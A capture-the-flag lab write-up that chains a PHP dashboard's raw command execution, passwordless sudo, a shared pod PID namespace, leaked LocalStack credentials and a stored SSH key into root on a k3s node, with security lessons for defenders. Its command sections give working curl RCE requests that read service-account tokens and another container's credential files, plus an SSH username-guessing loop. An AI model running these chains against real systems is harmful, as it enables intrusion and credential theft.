# Lab Seoul — PHP RCE Panel → Shared PID Namespace → Leaked Cloud Secret → Bastion SSH Key → Root

> **Safety and sharing note:** This write-up intentionally excludes the live AWS-style credentials, the decoded SSH private key, and the final flag value, consistent with the rest of this repo. Treat any lab token, password, key, or flag as a secret and rotate/revoke it after the session.

## Lab objective

Single machine, 150 points, no companion brief — pure recon-driven stage. `seoul` (176.16.204.109) turned out to be the most layered lab in this set: a custom web app with a built-in command-execution feature, a Kubernetes pod sharing its PID namespace with a "hidden" sidecar container, credentials for a local AWS emulator (LocalStack), and finally a cloud-stored SSH key that unlocks direct root login on the real node. No Kubernetes Dashboard misconfig this time — the k3s control plane (6443, 10250) was properly locked down from the start, which forced a completely different path in.

## Recon map

| Port | Service | Notes |
| --- | --- | --- |
| 22 | SSH (OpenSSH 8.9p1 Ubuntu) | Turned out to be the *final* entry point, not the first — needed a private key found much later |
| 80/443 | Traefik default backend | Same as other labs in this set — low priority, no matching vhost |
| 6443 | Kubernetes API server | Cleanly `401 Unauthorized` on every probe — properly locked down, unlike the previous k3s box in this series |
| 10250 | Kubelet API | `Unauthorized` on `/pods` — anonymous kubelet access disabled |
| **30080** | **Apache + PHP app ("System Dashboard")** | The actual entry point — a custom monitoring panel with a built-in "run any command" feature |
| 31796, 32126 | Unlabeled NodePorts | Dead ends — generic `404 page not found`, no further signal found |

## Answers and reasoning

| Step | Finding | Evidence |
| --- | --- | --- |
| 1 | k3s control plane is properly locked down this time | `6443`/`10250` both return clean `401`/`Unauthorized` on every anonymous probe — no dashboard misconfig available |
| 2 | Port 30080 hosts a custom PHP "System Dashboard" | `curl` returns full HTML with a dark theme and a sidebar; `Server: Apache/2.4.52` |
| 3 | The dashboard uses query-string "actions", one of which is raw command execution | Nav links: `?action=ping`, `?action=disk`, `?action=process`, `?action=custom`; the `custom` action's form has a `cmd` text field defaulting to `whoami` |
| 4 | `cmd` parameter executes arbitrary shell commands with no filtering | `?action=custom&cmd=whoami` returns `www-data` directly in the page's output panel — a built-in RCE feature, not even an injection bypass needed |
| 5 | `www-data` has full passwordless sudo | `sudo -l` → `(ALL) NOPASSWD: ALL` — instant root *inside the container* |
| 6 | Root inside the container isn't root on the node | `/root` is empty (just default dotfiles); `hostname` returns a pod name (`system-monitor-...`), confirming the app itself runs inside a k3s pod |
| 7 | The pod's own Kubernetes service account has minimal permissions | `SelfSubjectRulesReview` against the API server shows only `get/list` on `pods` and `get` on `pods/log` — no `create`, no `secrets`, no `exec` — the privileged-pod trick from the previous lab in this set does not apply here |
| 8 | The pod has `shareProcessNamespace: true` | `ps aux` from inside the `webapp` container shows processes belonging to *other* containers in the same pod, including `python3 /server.py` (the "hidden" `metrics-sidecar`) and `/pause` (the pod sandbox) |
| 9 | A shared PID namespace lets one container read another's files via `/proc/<pid>/root/` | As root (via `sudo`), `/proc/<sidecar-pid>/root/opt/app/config/` is reachable even though that volume was never mounted into our own container |
| 10 | That path holds AWS-style credentials for an internal **LocalStack** (AWS emulator) endpoint | Two hidden dotfiles, `.aws-config` and `.aws-creds`, contain an access key/secret key pair and an `endpoint_url` pointing at `aws-internal.localstack.svc.cluster.local:4566` — a cluster-internal DNS name, only reachable from inside the pod's network |
| 11 | LocalStack exposes a live Secrets Manager with a "bastion" key | `aws secretsmanager list-secrets` returns one entry, `prod-bastion-key`; `get-secret-value` returns a base64-encoded OpenSSH private key inside a JSON field |
| 12 | That key is a direct root credential for the actual node | Decoding it and running `ssh -i bastion_key root@176.16.204.109` succeeds immediately — full root shell on the real host, no further privilege escalation needed |

## Identity / attack chain

```text
System Dashboard (port 30080, PHP app)
  -> ?action=custom&cmd=<anything> -> arbitrary command execution as www-data
  -> sudo -l shows (ALL) NOPASSWD: ALL -> root, but only inside this container/pod

Pod has shareProcessNamespace: true
  -> ps aux reveals a second, otherwise-invisible container's process (metrics-sidecar)
  -> as root, /proc/<sidecar-pid>/root/ exposes that container's ENTIRE filesystem
  -> .aws-config + .aws-creds found at /opt/app/config -> real LocalStack credentials

LocalStack (in-cluster AWS emulator, aws-internal.localstack.svc.cluster.local:4566)
  -> aws secretsmanager list-secrets -> "prod-bastion-key"
  -> get-secret-value -> base64-encoded OpenSSH private key
  -> decode -> ssh -i bastion_key root@<node-ip> -> root on the real node -> flag
```

The web app's RCE was only the entry point, not the end goal — it granted root *in a container*, and the real prize (a usable SSH key for the actual node) was reachable only by pivoting sideways through a sibling container's filesystem and then through a cloud-service emulator most people would overlook entirely.

## Step-by-step commands

### Recon and finding the entry point

```bash
nmap -sV -sC -p- -T4 176.16.204.109

# System Dashboard found on 30080 — pull the full page and inspect its nav/forms
curl -s http://176.16.204.109:30080/ -o dashboard.html
grep -oE 'href="[^"]*"' dashboard.html
curl -s "http://176.16.204.109:30080/?action=custom" -o custom.html
grep -oE '<form[^>]*>|<input[^>]*>' custom.html
```

### Confirming and using the built-in RCE

```bash
# The 'custom' action's cmd field runs whatever you give it, no injection needed
curl -s "http://176.16.204.109:30080/?action=custom&cmd=whoami" | grep -A 3 'class="output"'

# Check privilege escalation options as the web server's own user
curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=id; sudo -l; find / -iname '*flag*' -not -path '/proc/*' 2>/dev/null; find / -perm -4000 -type f 2>/dev/null" \
  | grep -A 40 '<div class="output">'
# -> sudo -l shows (ALL) NOPASSWD: ALL
```

### Confirming root is container-local, then checking the pod's own K8s permissions

```bash
curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=sudo whoami; sudo ls -la /root; hostname; cat /proc/1/cgroup | head -5" \
  | grep -A 20 '<div class="output">'
# -> root confirmed, but /root is empty and hostname is a pod name -> we're in a container, not the node

TOKEN=$(curl -s -G "http://176.16.204.109:30080/" --data-urlencode "action=custom" --data-urlencode "cmd=sudo cat /var/run/secrets/kubernetes.io/serviceaccount/token" | grep -oE 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+')

curl -sk -X POST https://176.16.204.109:6443/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
# -> only get/list pods, get pods/log -- no create, no secrets, no exec
```

### Finding and using the shared PID namespace

```bash
curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=ps aux" \
  | grep -A 20 '<div class="output">'
# -> reveals python3 /server.py (PID of the "metrics-sidecar" container) alongside our own apache/php processes,
#    confirming shareProcessNamespace: true at the pod level

# Reach into that other container's filesystem via procfs (works because we're root and PID ns is shared)
curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=sudo ls -la /proc/<sidecar-pid>/root/opt/app/config/; sudo cat /proc/<sidecar-pid>/root/opt/app/config/.aws-config /proc/<sidecar-pid>/root/opt/app/config/.aws-creds" \
  | grep -A 40 '<div class="output">'
# -> AWS-style access key / secret key + endpoint_url pointing at an in-cluster LocalStack service
```

### Using the leaked credentials against LocalStack

```bash
curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=export AWS_ACCESS_KEY_ID=<decoded-access-key> AWS_SECRET_ACCESS_KEY=<decoded-secret-key> AWS_DEFAULT_REGION=us-east-1; EP=http://aws-internal.localstack.svc.cluster.local:4566; aws --endpoint-url=\$EP s3 ls; aws --endpoint-url=\$EP secretsmanager list-secrets" \
  | grep -A 40 '<div class="output">'
# -> two S3 buckets (low-value decoys) and one Secrets Manager entry: "prod-bastion-key"

curl -s -G "http://176.16.204.109:30080/" \
  --data-urlencode "action=custom" \
  --data-urlencode "cmd=export AWS_ACCESS_KEY_ID=<decoded-access-key> AWS_SECRET_ACCESS_KEY=<decoded-secret-key> AWS_DEFAULT_REGION=us-east-1; aws --endpoint-url=http://aws-internal.localstack.svc.cluster.local:4566 secretsmanager get-secret-value --secret-id prod-bastion-key" \
  | grep -A 20 '<div class="output">'
# -> SecretString contains a JSON field "private_key" holding a base64-encoded OpenSSH key
```

### Decoding the key and logging in directly as root

```bash
# Decode the base64 'private_key' field value into a real key file
base64 -d <<< "<base64-private-key-value>" > bastion_key
chmod 600 bastion_key

# The key's intended username wasn't given, so a short list of common ones was tried
for u in root ubuntu bastion admin ec2-user; do
  echo "== $u =="
  ssh -i bastion_key -o StrictHostKeyChecking=no -o ConnectTimeout=5 -o BatchMode=yes $u@176.16.204.109 whoami
done
# -> root worked immediately

ssh -i bastion_key -o StrictHostKeyChecking=no root@176.16.204.109 \
  "whoami; hostname; cat /root/*.txt 2>/dev/null"
```

**Flag (seoul / root — 150 pts):** captured and submitted — value redacted here (see safety note above)

## Tooling notes

- The PHP app's RCE feature (`?action=custom&cmd=...`) needed zero injection technique — the `cmd` parameter is passed straight to the shell. When a "custom command" field exists at all in an app like this, always try it completely unmodified before looking for a bypass.
- `shareProcessNamespace: true` on a Pod is easy to miss from the outside (it's not visible via the Dashboard API the way RBAC or Secrets are), but trivially confirmed from inside any container in the pod with a plain `ps aux`. Worth checking as a habit any time a pod has more than one container.
- `/proc/<pid>/root/` is a live view into another process's filesystem root. It works across containers in the same pod specifically because they share one PID namespace (and we had root privileges); it would not work for a process in a different pod or a different PID namespace.
- Hidden dotfiles (`.aws-config`, `.aws-creds`) are invisible to a bare `*` glob in bash — any directory listing worth trusting should use `ls -la`, not just a wildcard expansion, or dotfiles will silently go unnoticed.
- LocalStack's health endpoint (`/_localstack/health`) lists every emulated AWS service and whether it's enabled — a fast way to know what's even worth targeting (here: S3 and Secrets Manager were "running", most others were "disabled").
- The SSH private key came back as a single base64 string inside a JSON field (Secrets Manager's normal format for storing a whole file as one value) — it needed exactly one `base64 -d` to turn back into a normal, usable OpenSSH key file.

## Security lessons

- **A "run any command" feature in a web app is a complete compromise by design**, not a bug needing a clever bypass — if a dashboard exposes raw command execution, there is no safe way to expose it to untrusted users at all.
- **Passwordless, unrestricted `sudo` (`NOPASSWD: ALL`) defeats any other hardening** on that host. Even a correctly sandboxed, non-root web server process becomes a full root compromise the instant such a sudo rule exists.
- **`shareProcessNamespace: true` breaks container isolation between sibling containers in a pod.** Any container that can become root can read every other container's files in that pod through `/proc/<pid>/root/`, regardless of volume mounts or Kubernetes RBAC. Avoid this setting unless genuinely required, and never pair it with a container that has broad command-execution exposure.
- **Secrets copied into a shared volume by an init container are only as protected as the least-trusted container that can reach that volume** (or, as here, read it via procfs) — namespacing a volume mount doesn't help if the process namespace is shared anyway.
- **An internal service emulator (LocalStack) reachable only via in-cluster DNS is not automatically safe** — if its credentials leak through any other channel, the "internal-only" network boundary stops mattering.
- **Storing an SSH private key as a cloud secret is only as safe as every system that can read that secret.** A key meant to grant "bastion" access ended up reachable from an unrelated, low-privilege web app pod simply because that pod's sidecar happened to hold valid cloud credentials.

## Interview summary

> "A custom monitoring dashboard had a literal command-execution feature with no restrictions, which immediately gave me a shell as the web server user. That user had unrestricted passwordless sudo, so I was root — but only inside a Kubernetes pod, not on the real host. The pod had `shareProcessNamespace` enabled, so from inside my own container I could see a second, otherwise-hidden sidecar process and, because I was root, read straight into its filesystem through `/proc/<pid>/root/`. That filesystem held AWS-style credentials for an internal LocalStack instance, which in turn held a Secrets Manager entry containing a base64-encoded SSH private key for a 'bastion' account. Decoding that key and using it against the host's own SSH port logged me straight in as root. The chain crossed four completely different layers — a web app, Kubernetes pod isolation, a cloud-service emulator, and SSH — and the fix has to apply at every layer: never expose raw command execution, never grant blanket NOPASSWD sudo, never share PID namespaces between untrusted containers, and never let an unrelated workload hold credentials for secrets or systems it has no legitimate reason to touch."

---

*Flags submitted: 1/1 · Points: 150/150*
